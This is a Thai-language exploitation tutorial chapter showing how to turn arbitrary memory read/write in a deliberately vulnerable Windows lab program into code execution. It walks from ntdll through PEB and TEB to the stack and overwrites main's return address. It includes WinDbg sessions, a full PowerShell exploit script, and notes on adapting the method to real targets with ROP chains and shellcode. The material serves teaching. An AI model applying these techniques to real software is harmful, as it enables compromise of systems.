---
title: จาก Arbitrary Read/Write สู่ Code Execution
order: 60
draft: true
description: อ่าน และ เขียน memory ได้ทุกที่แล้ว แต่ Windows ไม่มี hook ให้ทับ เราจะคุม RIP ยังไง คำตอบคือเดินจาก ntdll ไป PEB ไป TEB จนถึง Stack
cover: /images/pwnbook/windows/heap-based/arbitrary-rw-to-code-execution/cover.png
downloads:
  - name: win-arbitrary-rw.zip
    url: /downloads/pwnbook/windows/win-arbitrary-rw.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บัคบน Heap ที่เราทำกันมา ไม่ว่าจะเป็น [Heap Overflow](/pwnbook/windows/heap-based/heap-overflow/), [Use After Free](/pwnbook/windows/heap-based/use-after-free/) หรือ [Type Confusion](/pwnbook/windows/heap-based/type-confusion/) ทุกโจทย์มี function pointer วางรอให้เราทับอยู่ข้าง ๆ พอดี

แต่บัคจริงหลายตัวไม่ได้ให้ function pointer มาครับ มันให้ของที่ดูเหมือนจะดีกว่า คือ **อ่าน และ เขียน memory ที่ไหนก็ได้** (`Arbitrary Read/Write`) เช่นทับ pointer กับ size ของ buffer ตัวหนึ่งได้

> 🤔 "ก็ดีแล้วนี่ เขียนได้ทุกที่ ก็ไปเขียนทับอะไรสักอย่างสิ"

เขียนทับ **อะไร** ล่ะครับ ?

ถ้าเป็น Linux เรามีคำตอบสำเร็จรูปอยู่หลายอัน เช่น `GOT` หรือ `__free_hook` แต่บน Windows

| ที่ที่เคยทับได้ | บน Windows |
|:---|:---|
| `GOT` | `IAT` ถูกตั้งเป็นอ่านอย่างเดียวหลังโหลดเสร็จ |
| `__malloc_hook` / `__free_hook` | ไม่มี |
| function pointer ใน `ntdll` / `kernel32` | มีอยู่บ้าง แต่ส่วนใหญ่ถูกเข้ารหัส (`EncodePointer`) หรือ มี `CFG` คุม |
| **`Return Address` บน Stack** | **เขียนได้เสมอ** |

เพราะฉะนั้นแล้วคำตอบมาตรฐานของ Windows คือ **กลับไปหา Stack** ครับ ปัญหาเดียวคือ เราไม่รู้ว่า Stack อยู่ที่ไหน บทนี้เราจะเดินไปหามันกัน

----
# โจทย์

```c title="arw.c" {17,24,27}
// arw.c
#include <stdio.h>
#include <stdlib.h>
#include <windows.h>

void win(void) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(void) {
    char cmd[8];
    unsigned long long addr, value;

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("main = %p\n", main);                    // ของแถม : address ของ main

    for (;;) {
        printf("> ");
        if (scanf("%7s", cmd) != 1) break;
        if (cmd[0] == 'r') {                        // r <addr>         อ่าน 8 byte
            scanf("%llx", &addr);
            printf("%016llx\n", *(unsigned long long *)addr);
        } else if (cmd[0] == 'w') {                 // w <addr> <value> เขียน 8 byte
            scanf("%llx %llx", &addr, &value);
            *(unsigned long long *)addr = value;
            puts("ok");
        } else {                                    // อย่างอื่น = ออก
            break;
        }
    }
    puts("bye");
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /Od /Zi arw.c /Fe:arw.exe /link /DEBUG
```

รอบนี้ compile แบบค่าเริ่มต้นเลยครับ `ASLR`, `DEP` และ `/GS` เปิดครบ

โปรแกรมนี้ไม่มีบัคให้หาครับ มัน **แจก** primitive ให้เลย: `r <addr>` อ่าน 8 byte และ `w <addr> <value>` เขียน 8 byte ผมตั้งใจให้เป็นแบบนี้เพราะบทนี้ไม่ได้สนใจว่าได้ primitive มายังไง แต่สนใจว่า **มีแล้วทำอะไรต่อ**

ของแถมอีกอย่างคือ address ของ `main` ที่พิมพ์ออกมาตอนเริ่ม (ในโลกจริงก็คือ Information Leak สักตัว)

> [!NOTE]
> สังเกตว่า address ทุกอย่างในบทนี้ **เปลี่ยนทุกครั้งที่รัน** (Stack, `PEB`, `TEB`) เราเลยใช้วิธี "รัน 2 รอบ" แบบบทก่อน ๆ ไม่ได้แล้วครับ exploit ต้อง **คุยโต้ตอบ** กับโปรแกรมที่กำลังรันอยู่ ผ่าน stdin / stdout

# แผนที่

ถ้าจำบท [Windows Process Internals](/pwnbook/windows/fundamental/windows-process-internals/) ได้ ทุกอย่างใน Process โยงถึงกันหมดครับ

```flow title="จาก address ของ main ไปถึง Return Address"
main | address ที่โปรแกรมบอกมา | ลบ offset ได้ base ของ `arw.exe`
IAT ของ arw.exe | ช่องของ `HeapAlloc` | ข้างในคือ address ของ `ntdll!RtlAllocateHeap` ได้ base ของ `ntdll`
ntdll!TlsBitMap | ตัวแปร global ใน `ntdll` | มี pointer ชี้เข้าไปใน `PEB`
PEB | ข้อมูลของ Process | `TEB` ของ thread แรกอยู่ถัดไป `0x1000`
TEB | `StackBase` ที่ offset `0x8` | ได้ขอบบนของ Stack
+ Stack | ไล่ลงมาหา Return Address ของ `main` | เขียนทับ
```

ทีละขั้นนะครับ

## ขั้นที่ 1 - 2: จาก arw.exe ไป ntdll

`IAT` ของ `.exe` เก็บ address ของ function ใน DLL ที่มันเรียกใช้ ซึ่งเราเขียนทับไม่ได้ แต่ **อ่านได้**

```text title="WinDbg" {2}
0:000> dps arw!_imp_HeapAlloc L1
00007ff6`a0133160  00007fff`6119bdb0 ntdll!RtlAllocateHeap
```

`arw.exe` import `HeapAlloc` จาก `kernel32.dll` ครับ แต่ `HeapAlloc` ใน `kernel32` เป็นแค่ป้ายที่ชี้ต่อไปหา `ntdll!RtlAllocateHeap` (เรียกว่า forwarded export) ช่องใน `IAT` เลยได้ address ของ `ntdll` มาตรง ๆ

| | offset |
|:---|:---|
| `main` | `arw.exe + 0x1040` |
| `IAT` ช่อง `HeapAlloc` | `arw.exe + 0x73160` |
| `RtlAllocateHeap` | `ntdll + 0x1bdb0` |

## ขั้นที่ 3: จาก ntdll ไป PEB

`PEB` ไม่ได้อยู่ใน module ไหนเลย มันเป็น memory ก้อนหนึ่งที่ Windows สุ่มที่ให้ตอนสร้าง Process แต่ `ntdll` ต้องใช้มันตลอดเวลา เลยมีตัวแปรหลายตัวที่ชี้เข้าไป

ผมหาด้วยวิธีบ้าน ๆ เลยครับ ให้ `WinDbg` ค้นใน section `.data` ของ `ntdll` ว่ามี 8 byte ตรงไหนที่มีค่าอยู่ในช่วงของ `PEB` บ้าง

```text title="WinDbg" {4,5}
0:000> r $peb
$peb=00000048f6baf000
0:000> .for (r $t0 = 0; @$t0 < 0x1000; r $t0 = @$t0 + 8) { s -q ntdll+16f000 Lb000 @$peb+@$t0 }
00007fff`612f50b8  00000048`f6baf080 400007ff`f722420d
00007fff`612f5088  00000048`f6baf240 00000000`00000000
0:000> ln ntdll+1750b8
(00007fff`612f50b0)   ntdll!TlsBitMap+0x8
0:000> dt ntdll!_PEB TlsBitmapBits
   +0x080 TlsBitmapBits : [2] Uint4B
```

เจอ 2 ที่ครับ ตัวแรกคือ `ntdll!TlsBitMap+0x8` ซึ่งเก็บค่า `PEB + 0x80` (address ของ field `TlsBitmapBits` ใน `PEB`) เพราะฉะนั้นแล้ว

```c
PEB = read64(ntdll + 0x1750b8) - 0x80
```

## ขั้นที่ 4: จาก PEB ไป TEB ไป Stack

```text title="WinDbg" {2,3,6}
0:000> r $peb, $teb
$peb=000000e6bbab9000 $teb=000000e6bbaba000
0:000> ? @$teb - @$peb
Evaluate expression: 4096 = 00000000`00001000
0:000> dq @$teb L3
000000e6`bbaba000  00000000`00000000 000000e6`bbd00000
000000e6`bbaba010  000000e6`bbcfd000
```

`TEB` ของ thread แรกอยู่ **ถัดจาก `PEB` ไป `0x1000` พอดี** ครับ และ ที่ offset `0x8` ของ `TEB` คือ `StackBase` (ขอบบนของ Stack) ตามด้วย `StackLimit` ที่ `0x10`

> [!NOTE]
> `PEB + 0x1000` ไม่ใช่กฎที่ Microsoft เขียนไว้ที่ไหนนะครับ เป็นสิ่งที่เห็นจากการทดลอง บน Lab ของผม (Windows Server 2022) exploit ที่ใช้ค่านี้รันผ่านทุกรอบที่ลอง (มากกว่า 10 รอบ) ถ้าเป็น Windows รุ่นอื่น หรือ โปรแกรมที่มีหลาย thread ต้องเช็คใหม่ครับ

## ขั้นที่ 5: หา Return Address

ได้ `StackBase` แล้ว แต่ `Return Address` ของ `main` อยู่ต่ำลงมาเท่าไหร่ ? ใน debugger ผมวัดได้ `0x6c8` แต่ระยะนี้ขึ้นกับ environment ของ Process เลยไม่ควรเชื่อ

วิธีที่แน่นอนกว่าคือ **ไล่อ่านลงมาทีละ 8 byte** จนเจอค่าที่เรารู้ครับ `main` ถูกเรียกจาก `__scrt_common_main_seh` และ `Return Address` ของมันคือ `arw.exe + 0x1594`

```text title="WinDbg"
0:000> bp arw!main
0:000> g
0:000> ? poi(@rsp) - arw
Evaluate expression: 5524 = 00000000`00001594
```

```memory
id: stack-walk
title: ไล่หา Return Address ของ main
caption: เริ่มจาก `StackBase - 8` แล้วอ่านลงมาทีละช่อง
[Stack ของ thread แรก]
StackBase-0x8 | 0 |
StackBase-0x10 | ... |
... | (frame ของ ntdll / kernel32) |
ret ของ main | arw.exe + 0x1594 | กลับไป __scrt_common_main_seh
ตัวแปรของ main | cmd, addr, value |
--- `read64` ช่องบนสุด ไม่ใช่ค่าที่เราหา
StackBase-0x8 #dim
--- ขยับลงมาเรื่อย ๆ ผ่าน frame ของ function ที่เรียก `main` มา
StackBase-0x10 #dim
... #dim
--- เจอ `arw.exe + 0x1594` นี่คือช่องที่ `main` จะใช้ตอน `ret`
ret ของ main #gold
--- `write64` ทับช่องนี้ แล้วสั่งให้ `main` จบ
ret ของ main = ret ; win | ของเรา #red
```

# เขียนทับ

เหลือแค่เขียนครับ แต่มีรายละเอียดเล็ก ๆ อย่างหนึ่ง ถ้าเขียน address ของ `win` ลงไปตรง ๆ Stack จะ **เยื้อง 8 byte** จากที่ function ปกติคาดไว้ (เพราะเรามาถึงด้วย `ret` ไม่ใช่ `call`) และ API บางตัวอย่าง `WinExec` จะพังตอนใช้ instruction ที่ต้องการ Stack ตรง 16 byte

วิธีแก้เหมือนในบท [ROP](/pwnbook/windows/stack-based/rop/) ครับ ใส่ gadget `ret` เปล่า ๆ คั่นไว้ 1 ตัว (ผมใช้ `ret` ตัวสุดท้ายของ `main` เอง ที่ `arw.exe + 0x1151`)

```stack title="Stack หลังเขียนทับ"
! ret ของ main | arw.exe + 0x1151 | `ret` (ขยับ Stack 8 byte) #red
! +0x8 | arw.exe + 0x1000 | `win` #red
```

> 🤔 "แล้ว `/GS` ล่ะ ? โปรแกรมนี้เปิดอยู่นะ"

`/GS` ตรวจ cookie ที่อยู่ **ระหว่าง** buffer กับ `Return Address` เพื่อจับ overflow ที่เขียนไล่ขึ้นมาครับ แต่เรา **เขียนตรงไปที่ช่อง `Return Address` เลย** ไม่ได้ผ่าน cookie สักตัว มันเลยไม่รู้เรื่อง

# Exploit

PowerShell คุยกับโปรแกรมผ่าน stdin / stdout ได้ด้วย `System.Diagnostics.Process` ครับ ผมเขียน `recvuntil`, `read64` และ `write64` ครอบไว้ให้หน้าตาเหมือนตอนใช้ `pwntools`

```powershell title="exploit.ps1"
# exploit.ps1 : คุยกับ arw.exe ผ่าน stdin / stdout
$psi = New-Object System.Diagnostics.ProcessStartInfo "C:\pwn\arw.exe"
$psi.UseShellExecute = $false
$psi.RedirectStandardInput = $true
$psi.RedirectStandardOutput = $true
$p = [System.Diagnostics.Process]::Start($psi)

function recvuntil($s) {                # อ่านจนกว่าจะเจอ $s
    $buf = ""
    while (-not $buf.EndsWith($s)) {
        $c = $p.StandardOutput.Read()
        if ($c -lt 0) { break }
        $buf += [char]$c
    }
    $buf
}
function read64([UInt64]$addr) {
    $p.StandardInput.WriteLine(("r {0:x}" -f $addr))
    $line = recvuntil "> "
    [Convert]::ToUInt64($line.Split("`n")[0].Trim(), 16)
}
function write64([UInt64]$addr, [UInt64]$value) {
    $p.StandardInput.WriteLine(("w {0:x} {1:x}" -f $addr, $value))
    recvuntil "> " | Out-Null
}

# [1] base ของ arw.exe จาก address ของ main
$banner = recvuntil "> "
$main   = [Convert]::ToUInt64($banner.Split("`n")[0].Split("=")[1].Trim(), 16)
$exe    = $main - 0x1040
"exe    = 0x{0:x}" -f $exe

# [2] IAT ของ arw.exe -> ntdll
$ntdll  = (read64 ($exe + 0x73160)) - 0x1bdb0           # HeapAlloc = ntdll!RtlAllocateHeap
"ntdll  = 0x{0:x}" -f $ntdll

# [3] ntdll!TlsBitMap.Buffer -> PEB
$peb    = (read64 ($ntdll + 0x1750b8)) - 0x80           # ชี้ไปที่ PEB->TlsBitmapBits
"PEB    = 0x{0:x}" -f $peb

# [4] TEB ของ thread แรกอยู่ถัดจาก PEB -> StackBase
$teb    = $peb + 0x1000
$stack  = read64 ($teb + 8)
"TEB    = 0x{0:x}" -f $teb
"stack  = 0x{0:x}" -f $stack

# [5] ไล่ลงมาจาก StackBase หา Return Address ของ main
$target = $exe + 0x1594
$slot   = $stack - 8
while ((read64 $slot) -ne $target) { $slot -= 8 }
"ret    = 0x{0:x}" -f $slot

# [6] เขียนทับ : ret (จัด stack ให้ตรง) แล้วตามด้วย win
write64 $slot       ($exe + 0x1151)
write64 ($slot + 8) ($exe + 0x1000)

# [7] ให้ main return
$p.StandardInput.WriteLine("q")
$p.StandardOutput.ReadToEnd()
```

![calc](/images/pwnbook/windows/heap-based/arbitrary-rw-to-code-execution/arw-calc.png "เดินจาก main ไปถึง Stack แล้วเขียนทับ Return Address")

`exe` → `ntdll` → `PEB` → `TEB` → `stack` → `ret` ครบทุกขั้น แล้วพอสั่ง `q` โปรแกรมพิมพ์ `bye` ตามปกติ ก่อนที่ `main` จะ `ret` ไปหา `win` ครับ ^^

ผมรันซ้ำ 10 รอบได้ทั้ง 10 รอบ และ ดูที่ค่า `PEB` กับ `stack` ในแต่ละรอบได้เลยว่าไม่ซ้ำกันสักรอบ

# ในโลกจริง

โจทย์นี้จบที่ `win` แต่ของจริงไม่มี `win` ครับ สิ่งที่เปลี่ยนคือ **ของที่เขียนลงไป** ไม่ใช่วิธีหา Stack

| ถ้าเป็น exploit จริง | ทำยังไง |
|:---|:---|
| ไม่มี `win` | เขียน `ROP` chain ลงไปแทน เช่นเรียก `VirtualProtect` แล้วกระโดดไป shellcode เหมือนบท [ROP + VirtualProtect](/pwnbook/windows/stack-based/rop-virtualprotect/) (gadget หาจาก `ntdll` ที่เรารู้ base แล้ว) |
| ไม่มี leak ของ `.exe` | เริ่มจาก leak ตัวอื่น เช่น address ของ Heap แล้วอ่าน field ใน `_HEAP` ที่ชี้เข้าไปใน `ntdll` |
| มี `CET Shadow Stack` | เขียนทับ `Return Address` ไม่ได้แล้ว ต้องหาเป้าหมายอื่น (ผมไม่ได้ทดลอง) |
| โปรแกรมมีหลาย thread | ต้องหา `TEB` ของ thread ที่ถูกต้อง |

เส้นทางเต็ม ๆ ที่ใช้กันใน CTF ครับ

```flow title="เส้นทางที่ใช้บ่อย"
Heap | leak จากบัค | `_HEAP` มี pointer เข้าไปใน `ntdll`
ntdll | `PebLdr`, `TlsBitMap` | ได้ `PEB` และ list ของ module ที่โหลดอยู่
PEB | `ImageBaseAddress`, `Ldr` | ได้ base ของ `.exe` และ DLL ทุกตัว
IAT | ของ `.exe` หรือ DLL | ได้ `kernel32` (สำหรับ `WinExec`, `VirtualProtect`)
TEB | `StackBase` | ได้ Stack
+ Stack | `Return Address` | `ROP`
```

> [!NOTE]
> ในบทนี้ผมทดลองแค่เส้นทางที่เริ่มจาก address ของ `.exe` นะครับ เส้นทางที่เริ่มจาก Heap ในตารางด้านบนมาจากเอกสารอ้างอิงด้านล่าง ผมไม่ได้ลองเอง

# สรุป

- บน Windows ไม่มี `GOT` หรือ hook ให้ทับ เป้าหมายมาตรฐานของ Arbitrary Write คือ `Return Address` บน Stack
- ทุกอย่างใน Process โยงถึงกัน: `IAT` → `ntdll` → `PEB` → `TEB` → `StackBase`
- หาช่อง `Return Address` ด้วยการไล่อ่านจาก `StackBase` ลงมาจนเจอค่าที่รู้
- การเขียนตรงไปที่ `Return Address` ไม่ผ่าน Stack Cookie เลย `/GS` ช่วยไม่ได้
- exploit ต้องโต้ตอบกับ Process ตัวเดียวตลอด เพราะ Stack กับ `PEB` เปลี่ยนที่ทุกครั้งที่รัน

# อ้างอิง

- [Windows 10 Nt Heap Exploitation](https://www.slideshare.net/AngelBoy1/windows-10-nt-heap-exploitation-english-version) ของ Angelboy (เส้นทาง Heap → `ntdll` → `PEB` → Stack)
- [Disclosing stack data from the default heap on Windows](https://j00ru.vexillium.org/2016/07/disclosing-stack-data-from-the-default-heap-on-windows/) ของ j00ru

รายการอ้างอิงในบทนี้ผมตามมาจาก [WinPwn](https://github.com/leesh3288/WinPwn) ของ leesh3288 ซึ่งรวม resource ของ Windows pwn ไว้เยอะมากครับ

ประมาณนี้ครับ!
